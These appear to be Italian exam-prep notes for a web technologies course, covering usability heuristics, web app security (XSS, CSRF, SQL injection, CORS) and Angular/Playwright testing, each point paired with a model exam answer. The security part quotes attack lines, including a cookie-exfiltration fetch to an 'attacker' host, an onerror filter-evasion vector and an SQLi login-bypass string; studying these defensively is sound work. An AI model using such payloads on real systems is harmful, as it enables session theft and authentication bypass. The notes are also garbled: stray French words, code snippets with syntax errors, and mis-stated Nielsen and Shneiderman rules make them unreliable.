2. **8 regole di Shneiderman → (1) mira alla coerenza; (2) consenti abbreviazioni per esperti; (3) info di feedback; (4) chiusura dei dialoghi; (5) prevenzione degli errori; (6) permessi di annullamento (undo); (7) allow reversal of actions; (8) allow central locus of control. In sintesi: coerenza, abbreviazioni, feedback, chiusura, prevenzione errori, undo, controllo centrale.**
   **Domanda tipica (G55):** «Elenca le regole di Shneiderman» → Risposta: le 8 sopra, con una frase ciascuna; es. "prevenzione errori: conferma prima di azioni distruttive". Motivazione: elenco da ricordare integralmente.

3. **10 euristiche di Nielsen-Molich → visibilità dello stato del sistema; corrispondenza tra sistema e mondo reale; libertà e controllo dell'utente; coerenza ed errori; riconoscimento plutôt che ricordo; flessibilità ed efficienza; estetica e design minimalista; aiuto agli utenti nel riconoscere e diagnosticare errori; prevenzione degli errori; help e documentazione. Meno = meglio ("less is more", legge di Hick: più opzioni → più tempo di decisione; mappature naturali tra controllo ed effetto).**
   **Domanda tipica (G56):** «Elenca le 10 euristiche» → Risposta: le 10 sopra, con una spiegazione breve; citare less-is-more e Hick come corollari. Motivazione: elenco da memoria.

4. **lingua utente → l'interfaccia parla la lingua dell'utente: termini del dominio, non gergo tecnico; localizzazione = adattare non solo lingua ma unità, formato date, convenzioni culturali.**

5. **Recognition over recall → è meglio far riconoscere che ricordare: menù, opzioni visibili, suggerimenti; l'utente non deve ricordarsi codice/comandi. Esempio: autocomplete, icone con etichetta, cronologia.**
   **Domanda tipica (G56):** «Riconoscimento vs ricordo con esempio» → Risposta: riconoscimento = opzioni visibili (menù, autocomplete); ricordo = deve ricordarsi la sequenza (codice, comandi); l'interfaccia deve preferire il riconoscimento perché la memoria di lavoro è limitata. Motivazione: euristica centrale.

6. **Coerenza → tre livelli: coerenza interna (stesso prodotto: stessi termini, stesse icone per stessa funzione), coerenza delle informazioni (stessi dati mostrati allo stesso modo), coerenza esterna (stessa piattaforma/concorrenti: convenzioni note). La coerenza riduce il carico di apprendimento.**
   **Domanda tipica (G57):** «Che tipi di coerenza?» → Risposta: interna (dentro il prodotto), informazioni (stessi dati stessa rappresentazione), esterna (convenzioni di piattaforma/settore); motivazione: riduce apprendimento e errori. Motivazione: tripartizione da citare.

7. **Feedback → ogni azione produce un esito visibile entro tempi accettabili; non solo messaggi di errore: anche progresso (barre di caricamento), conferme, stato. Il feedback deve persistere quando serve (es. indicatore salvataggio) e non deve essere astratto (dire "salvato" non "operazione completata con codice 200").**
   **Domanda tipica (G57):** «Cos'è il feedback e quando serve?» → Risposta: esito visibile di ogni azione; serve sempre, non solo sugli errori; deve essere specifico e persistente se l'azione ha effetti longavi. Motivazione: regola operativa.

8. **Tempi di risposta → tabella: `< 0,1s = immediato, sembra che il sistema risponda per istinto; `< 1s = flusso di pensiero continuo, lieve perdita di continuità se interrotto; ~10s = attenzione concentrata, servono indicatori di attività; >10s = l'utente perde l'attenzione → feedback di progresso e possibilità di abbandonare.**
   **Domanda tipica (G57):** «Tempi di risposta e their effect» → Risposta: le quattro soglie sopra con l'effetto percettivo; motivazione: guida quando serve un indicatore di caricamento.

9. **Labor Perception Bias → gli utenti sovrastimano il tempo che le loro azioni richiedono (e il lavoro che svolgono): tendono a pensare che tutto sia più veloce/lento di quanto sia. Conseguenza di design: non basarsi sull'autostima dell'utente per tempi; mostrare progresso reale.**
   **Domanda tipica (G57):** «Cos'è il Labor Perception Bias?» → Risposta: gli utenti sovrastimano il tempo/lavoro delle proprie azioni; quindi non calibrare i tempi sull'autostima dell'utente ma mostrare progresso reale. Motivazione: giustifica indicatori di attività.

10. **Uscite chiare → ogni azione deve avere un esito chiaro (riuscita/fallita); Undo per massimo ~10 secondi (finché l'utente non si è allontanato dall'azione); conferma per azioni distruttive/irreversibili.**

11. **Scorciatoie → per utenti esperti: abbreviazioni, hotkey, gesture; devono essere opzionali (non ostacolano i principianti) e discoverable (documentate).**

12. **Messaggi di errore → 4 regole di Shneiderman: (1) in linguaggio comune, non codice; (2) indicare il problema con precisione; (3) proporre una soluzione; (4) in modo negativo ma non offensivo. Termini offensivi da evitare: "invalid input", "illegal", "wrong". Livelli: errore inline sul campo, banner, modale per errori gravi.**
    **Domanda tipica (G62/G63):** «Come si progetta un messaggio di errore?» → Risposta: linguaggio comune, problema specifico, soluzione proposta, tono non offensivo; esempio: "Il campo email manca la chiocciola — aggiungi @dominio". Motivazione: le 4 regole sono citate testualmente.

13. **Prevenzione errori → meglio prevenire che correggere: default sensati, vincoli sul campo (max, formato), conferma prima di azioni distruttive, disabilitare azioni non disponibili, suggerimenti contestuali. Distinzione centrale: slip vs mistake.**
    **Domanda tipica (G63):** «Slip o mistake? Come si prevengono?» → Risposta: slip = errore di esecuzione con modello mentale corretto (es. click sbagliato, capture error: il sistema fa qualcosa che non volevi perché il comportamento è automatico); mistake = modello mentale errato (es. uso sbagliato della funzione). Prevenzione: default, vincoli, conferma, undo. Motivazione: distinzione richiesta d'esame.

14. **Manuali/aiuto → «gli utenti non leggono i manuali»: l'aiuto deve essere contestuale (help nel punto d'uso), cercando le parole dell'utente, non del sistema.**

15. **Usabilità universale → il design deve funzionare per il maggior numero possibile di utenti; esempio curb cut effect: la rampa per le carrozzine migliora l'uso per tutti (passeggini, valigie). Principio: soluzioni per i casi extremi migliorano l'esperienza media.**

16. **Dialoghi con chiusura → ogni dialogo si chiude con un esito esplicito (OK/annulla) e un ritorno al contesto; esempio e-commerce: dopo l'acquisto conferma + riepilogo + azione successiva (tracciamento), non un vicolo cieco.**
## Lezione 32 — Web App Security

### Fondamenti

1. **Sicurezza = triade → confidentiality (nessuno non autorizzato legge), integrity (nessuno non autorizzato modifica), availability (il servizio risponde a chi deve). Livelli di attacco: network (sniffing, MITM) e application (input non fidato: XSS, CSRF, SQLi).**
   **Domanda tipica (G65):** «Definisci sicurezza web e i suoi livelli» → Risposta: triade C/I/A + attacco a livello di rete vs livello applicativo (dove agiscono XSS/CSRF/SQLi). Motivazione: définition base di tutta la lezione.

2. **Catena stack / anello più debole → la sicurezza è alta quanto il livello più debole: browser, server, DB, dipendenze, deploy. Igiene: monitorare advisory (CVE), librerie mantenute (non abandoned), aggiornamenti regolari, least privilege (ogni componente col minimo permesso necessario).**
   **Domanda tipica (G65):** «Perché basta un anello debole?» → Risposta: un attaccante sceglie il punto più debole (es. libreria non aggiornata) anche se il resto è solido; da qui l'igiene: advisory, librerie mantenute, patch, least privilege. Motivazione: giustifica la manutenzione.

3. **OWASP → organizzazione di riferimento; il suo Top 10 elenca le vulnerabilità web più diffuse (injection, broken auth, XSS, ecc.); citarlo come standard di riferimento per classificare gli attacchi.**

4. **XSS (Cross-Site Scripting) → iniezione di codice client-side executed nel browser della vittima. Conseguenze: furto cookie/sessione, lettura/modifica di localStorage, manipolazione della pagina, cattura di eventi (keylogger JS). Filter evasion: filtri naïve si aggirano con maiuscole/attributi/event handler (es. `<img onerror=...>`). Esfiltrazione: il codice malevolo invia i dati rubati a un server esterno (es. `fetch('https://attacker/'+document.cookie)`).**
   **Domanda tipica (G66):** «Cosa può fare un XSS e come si evade un filtro?» → Risposta: ruba cookie/localStorage, manipola la pagina, ascolta eventi; evasione con varianti sintattiche (case, handler, encoding); esfiltrazione verso dominio esterno. Motivazione: attacco centrale del programma.

5. **Escaping/sanitizzazione → la difesa è rendere inoffensivo il contenuto: escaping = convertire i caratteri speciali in entità (`<` → `&lt;`, quindi `<script>` diventa testo visibile, non eseguibile); sanitizzazione = ripulire il markup allowing solo tag/attributi sicuri (es. libreria `sanitize` su Node, DOMPurify). Regola: escaping per il contesto (HTML, attribute, JS, URL sono contesti diversi).**
   **Domanda tipica (G66):** «Escaping vs sanitizzazione?» → Risposta: escaping codifica i caratteri speciali (`&lt;script&gt;`) così il browser mostra testo; sanitizzazione rimuove/normalizza le parti insicure del markup; si applica per contesto. Motivazione: le due difese distinte.

6. **Angular: sanitizzazione automatica → Angular escapa automaticamente i binding `{{ }}` e le proprietà: il XSS da interpolazione è già coperto. Per HTML volutamente "trustato" si usa `DomSanitizer.bypassSecurityTrustHtml(html)`: salta la sanitizzazione, quindi va usato solo su contenuto fidato, mai su input utente.**
   **Domanda tipica (G67):** «Angular è immune a XSS?» → Risposta: no: i binding sono escapati di default, ma se si usa bypassSecurityTrustHtml (o innerHTML con contenuto utente non ripulito) si riapre la vulnerabilità; la regola è non bypassare mai input non fidato. Motivazione: trappola classica d'esame.

7. **CSRF (Cross-Site Request Forgery) → il browser allega automaticamente i cookie del sito a OGNI richiesta verso quel dominio, anche se partita da un altro sito. Attaccante fa partire una richiesta autenticata a nome dell'utente (es. bonifico). Diagramma (mermaid): utente loggato su Banca → apre pagina malevole → form POST nascosto verso banca → browser allega cookie → banco esegue l'azione.**
   **Domanda tipica (G66):** «Perché CSRF funziona?» → Risposta: perché i cookie viaggiano automaticamente con ogni richiesta verso il dominio, quindi il server non distingue richiesta voluta da iniettata; il form POST nascosto è il vettore tipico. Motivazione: meccanismo alla base.

```mermaid
sequenceDiagram
  participant V as Vittima (browser)
  participant A as Sito malevolo
  participant B as Web app legittima (banca)
  V->>B: login (riceve il cookie sid)
  V->>A: click sul link malevolo
  A->>B: POST /transfer nascosto verso il sito legittimo
  B->>V: il browser allega il cookie sid alla richiesta
  Note over V,B: la richiesta porta il cookie valido:\nla banca esegue il trasferimento
```

8. **Synchronizer token pattern → il server genera un token imprevedibile per sessione/form e lo esige in ogni richiesta mutante; il token viaggia nel corpo/header, NON nei cookie, quindi l'attaccante non può conoscerlo. Condizioni di sicurezza: (1) nessuna XSS (altrimenti ruba anche il token), (2) token non predicibile. Libreria Node: `tiny-csrf`.**
   **Domanda tipica (G66):** «Come funziona il token synchronizer?» → Risposta: token segreto per sessione richiesto a ogni POST; funziona solo se non c'è XSS e il token è imprevedibile; es. tiny-csrf. Motivazione: la difesa standard citata a lezione.

9. **SQL injection → input utente concatenato nella query cambia la semantica SQL. Esempio da appunti: login con username `luigi@webtech-sh.op' --` e qualunque password: la `'` chiude la stringa e `--` commenta il resto della query (controllo password rimosso). Difese: prepared statements con parametri (`SELECT ... WHERE user=$1 AND pass=$2`, bind dei valori: il DB tratta il valore come dato, mai come codice), query builder/ORM (es. Sequelize), allowlist per ordinamenti dinamiche.**
   **Domanda tipica (G65):** «Spiega la SQLi con l'esempio del login» → Risposta: `luigi@webtech-sh.op' --` chiude la stringa e commenta il controllo password; difesa = prepared statements con $1/$2 e bind (Sequelize), perché il valore non viene mai ri-processato come SQL. Motivazione: esempio esatto degli appunti.

```sql
SELECT * FROM Users
WHERE email = 'luigi@webtech-sh.op' --' AND password = '...' AND deletedAt IS NULL
```
```js
models.sequelize.query(
  'SELECT * FROM Users WHERE email = $1 AND password = $2',
  { bind: [ req.body.email, security.hash(req.body.password) ] }
);
```

10. **Session hijacking → furto dell'identificatore di sessione (cookie rubato via XSS o sniffing) → l'attaccante impersona l'utente; difese: cookie HttpOnly+Secure+SameSite, rigenerazione sessione al login, timeout.**

11. **Validazione input → client-side per UX, MA aggirabile (devtools, curl): la validazione di sicurezza è SEMPRE server-side. Regola: fidarsi solo del server; il client è solo comfort.**
    **Domanda tipica (G65):** «Basta validare lato client?» → Risposta: no, è aggirabile (devtools/richiesta diretta); il server deve ri-validare tutto; il client serve solo per UX. Motivazione: principio non negoziabile.

12. **SOP (Same-Origin Policy) → il browser impedisce a una pagina di leggere risposte di un altro origine. Origine = tripletta protocollo+host+porta. Tabella appunti su store.webtech.com: stessa origine = stesso protocollo+stesso host+stessa porta; cambia uno dei tre → origine diversa → blocco. ECCEZIONE: le richieste "semplici" (es. form) partono ma la risposta non è leggibile.**
    **Domanda tipica (G67):** «Definisci origine e SOP» → Risposta: origine=protocollo+host+porta; SOP vieta la lettura cross-origin; example store.webtech.com. Motivazione: definizione esatta richiesta.

13. **CORS → meccanismo per consentire richieste cross-origin controllate: il browser invia header `Origin`; il server risponde `Access-Control-Allow-Origin` (dominio specifico o `*`); senza header appropriato il browser BLOCCA la risposta. Default: proibito; `*` abilita tutti ma non con credenziali.**
    **Domanda tipica (G67):** «Come funziona CORS?» → Risposta: header Origin dalla pagina, Access-Control-Allow-Origin dal server; senza, il browser blocca; `*`=tutti ma incompatibile con cookie/credenziali. Motivazione: coppia di header da citare.

14. **Difese difensive riassuntive → output encoding per contesto, CSP, cookie flags, rate limiting, log/monitoring: citabili come misure complementari alle difese sopra.**

## Lezione 33 — Web Testing

### Fondamenti di testing

1. **Verifica statica vs dinamica → statica = analisi senza eseguire il codice: code review, taint analysis, model checking, linting; dinamica = esecuzione con input (testing). Le due si completano: la statica trova difetti strutturali, la dinamica comportamento reale.**
   **Domanda tipica:** «Statica vs dinamica?» → Risposta: statica senza esecuzione (review, taint, model checking), dinamica con esecuzione (test); complementari. Motivazione: classificazione base.

2. **Definizione di test → si verifica che un SUT (System Under Test) si comporti come atteso: fasi Arrange (prepara stato/dipendenze) → Act (esegui l'azione) → Assert (verifica l'output). Testing pyramid: molti unit test (veloci, isolati), pochi E2E (lenti, fragili): la piramide bilancia costo e copertura.**
   **Domanda tipica (G50):** «Fasi di un test e piramide» → Risposta: Arrange/Act/Assert; piramide = base unit test larga, vetta E2E stretta, perché i test E2E sono lenti e fragili. Motivazione: struttura standard.

3. **Sfide del testing web → (1) asincrono (risposte di rete, animazioni: il test non sa quando finisce l'operazione); (2) dipendenze esterne (API, DB, terzi); (3) fragilità/flakiness: lo stesso test passa e fallisce senza modifiche al codice (tempi, rete). Mitigazione: test double, waiting strategies, isolamento.**
   **Domanda tipica (G51):** «Perché le web app sono difficili da testare?» → Risposta: asincronia, dipendenze, flakiness; risposte con le mitigazioni. Motivazione: motiva tutto il resto della lezione.

4. **Unit testing Angular → framework: Jasmine (asserzioni) + Karma (runner browser). File: `<nome-componente>.spec.ts`. Struttura: `describe` (gruppo), `beforeEach` (setup), `it` (caso), `expect(...).toBe/toEqual`. Iniezione: `TestBed.configureTestingModule` + `TestBed.inject(Servizio)` per ottenere il componente/servizio. Comando: `ng test` (watch) per eseguire.**
   **Domanda tipica (G52):** «Come si scrive un unit test in Angular?» → Risposta: spec.ts con describe/beforeEach/it/expect, TestBed.inject, ng test; citare Jasmine/Karma. Motivazione: ricetta pratica.
```ts
describe('CalculatorService', () =>` {
  beforeEach(() =>` {
    TestBed.configureTestingModule({});
    service = TestBed.inject(CalculatorService);
  });
  it('should sum two positive numbers correctly', () =>` {
    expect(service.sum(42, 58)).toBe(100);
  });
});
```

5. **Test double + spy → le dipendenze si sostituiscono con doppi: spy = tracciare/controllare il comportamento. `jasmine.createSpyObj('TodoService', ['getTodos'])`; poi `spy.and.returnValue(of(todos))` per unObservable di risposta; nel template si usa `fixture.detectChanges()` per eseguire il ciclo di vita; per interrogare il DOM: `DebugElement` (es. `queryAll(By.css(...))`).**
   **Domanda tipica (G52):** «Cos'è uno spy e a cosa serve?» → Risposta: doppi di dipendenza con comportamento controllato (createSpyObj + and.returnValue); isola il componente dalla vera dipendenza; fixture.detectChanges() per rendering. Motivazione: meccanismo d'isolamento.
```js
restBackendSpy = jasmine.createSpyObj('RestBackendService', ['getTodos']);
restBackendSpy.getTodos.and.returnValue(of(todos));
```

6. **Code coverage → quante righe/rami sono eseguiti dai test: comando `ng test --no-watch --code-coverage`, report in `/coverage`. Metriche: Statements, Branches, Functions, Lines. La coverage indica cosa NON è testato, non garantisce la correttezza.**
   **Domanda tipica (G53):** «Cos'è la coverage e le sue metriche?» → Risposta: percentuale di codice eseguito dai test; metriche Statements/Branches/Functions/Lines; report /coverage; non prova la correttezza. Motivazione: limitazione da citare.

7. **E2E testing → testa l'app come la usa l'utente: flussi completi via UI. Due approcci: via REST API (veloce, ma non testa la UI) o via pagine reali (lento, realistico). Ogni step: seleziona un elemento + interagisci (click, fill). Si usano i locator (punto 8).**
   **Domanda tipica (G55):** «Che cos'è un test E2E e i suoi due approcci?» → Risposta: testa l'app come l'utente: via REST API (veloce, non testa la UI) o via pagine reali (lento, realistico); ogni step = seleziona elemento + interagisci. Motivazione: distingue i due livelli di test E2E.

8. **Locator → come si individua un elemento: (1) coordinate assolute (fragili: cambiano con layout/risoluzione); (2) visual-based (es. SikuliX: cerca immagini); (3) layout/DOM-based (CSS, XPath, testo). Compromesso: né troppo generico (seleziona elementi sbagliati) né troppo specifico (si rompe a ogni modifica). In Playwright: locator semantici (getByText ecc., punto 12).**
   **Domanda tipica (G54):** «Tre strategie di locator e il compromesso?» → Risposta: coordinate, visual, layout-based; né troppo generico né troppo specifico; i semantici di Playwright sono la via moderna. Motivazione: compromesso citato testualmente.

9. **Flakiness → test non deterministico: passa/fallisce a parità di codice. Cause: dipendenza dai tempi (rete, animazioni), stato condiviso, ordine. Mitigazione: waiting strategies (attesa esplicita dello stato, non sleep), isolamento, niente carry-over tra test.**
   **Domanda tipica (G56):** «Cos'è la flakiness e come si mitiga?» → Risposta: test non deterministico che passa/fallisce a parità di codice; cause: tempi (rete, animazioni), stato condiviso, ordine; mitigazione: waiting strategies esplicite, isolamento, no carry-over. Motivazione: problema pratico dei test web.

10. **Fragilità → il test fallisce per modifiche LEGITTIME alla UI (cambio di selettore/testo) quando i locator sono rigidi. Differenza da flakiness: fragilità = fallimento deterministico su cambio reale; flakiness = fallimento casuale. Mitigazione: locator semantici stabili.**
   **Domanda tipica (G56):** «Fragilità vs flakiness?» → Risposta: fragilità = fallimento deterministico su modifiche legittime della UI con locator rigidi; flakiness = fallimento casuale a parità di codice; mitigazione della fragilità: locator semantici stabili. Motivazione: distinzione richiesta d'esame.

11. **Isolamento E2E → ogni test parte da stato pulito e l'ordine non deve influire (eseguibili in qualunque ordine, anche in parallelo). Due strategie: start from scratch (nuovo ambiente/DB per test) oppure clean-up (ripristino dello stato dopo ogni test). No carry-over di dati tra test.**
    **Domanda tipica (G55):** «Come si isola un test E2E?» → Risposta: stato iniziale garantito: start from scratch o clean-up; ordine invariante e parallelizzazione possibile solo con isolamento. Motivazione: requisito d'ordine/parallelo.

12. **Playwright → framework E2E di Microsoft, rilasciato il 31 gennaio 2020; supporta TS/JS, C#, Java, Python. Concorrenti/storia: Selenium (2009), Cypress (2014), Puppeteer (2017, solo Chrome). Setup: `npm init playwright@latest`. BrowserContext = contesto incognito/isolato per test (niente stato condiviso); Test Fixtures: `{ page }` nel corpo del test dà la pagina già pronta.**
    **Domanda tipica (G56):** «Cos'è Playwright e i suoi elementi base?» → Risposta: E2E Microsoft 31/1/2020, linguaggi TS/JS/C#/Java/Python, setup npm init playwright@latest; BrowserContext incognito + fixture { page }. Motivazione: définition del tool.
   ```ts
import { test, expect } from '@playwright/test';
test('has title', async ({ page }) =>` {
  await page.goto('https://playwright.dev/');
  await expect(page).toHaveTitle(/Playwright/);
});
```

13. **Locator Playwright → semantici: `getByText`, `getByLabel`, `getByPlaceholder`, `getByAltText`, `getByTitle`, `getByTestId` (rete di sicurezza per elementi senza testo/label). Azioni: `fill`, `clear`, `press`, `check`, `selectOption`, `click`, `dblclick`. Matcher/asserzioni: `toBeVisible`, `toContainText`, `toHaveClass`, `toBeDisabled`, `toBeEmpty`, `toBeInViewport`, `toBeDefined`.**
    **Domanda tipica (G56):** «Locator e azioni Playwright?» → Risposta: elenco getBy* + azioni fill/click/... + matcher; getByTestId come fallback. Motivazione: memoria operativa.

14. **Capture and Replay / Test Generator → Playwright registra le azioni dell'utente e genera il codice: il codice generato è un PUNTO DI PARTIRE, non il test finale: va ripulito (locator stabili, asserzioni, isolamento). Il replay da solo non basta come suite.**
   **Domanda tipica (G56):** «A cosa serve il Test Generator di Playwright?» → Risposta: registra le azioni e genera codice; il codice generato è un punto di partenza da ripulire (locator stabili, asserzioni, isolamento), non il test finale. Motivazione: limite del capture-replay.

15. **Test manuale vs automatizzato → tabella: manuale = esplorativo, USabilità, casi rari, costo per esecuzione alto ma copertura di giudizio; automatizzato = ripetitivo, regressione, veloce, costoso da scrivere/mantenere, non valuta USabilità. Regola: automatizzare ciò che è ripetibile e critico; manuale per scoperta.**
    **Domanda tipica (G57):** «Manuale o automatizzato?» → Risposta: tabella con pro/contro; automatizzare regressione e flussi critici, manuale per usabilità ed esplorazione. Motivazione: scelta motivata.

16. **Assertion library/asserzioni custom → oltre ai matcher di Playwright, si possono scrivere asserzioni su stato (DB, API) per verifiche non visibili in UI.**

17. **Smoke test → sottoinsieme minimo di test che verifica che il build sia avviabile/funzionante prima della suite completa; da citare come livello di regressione leggera.**

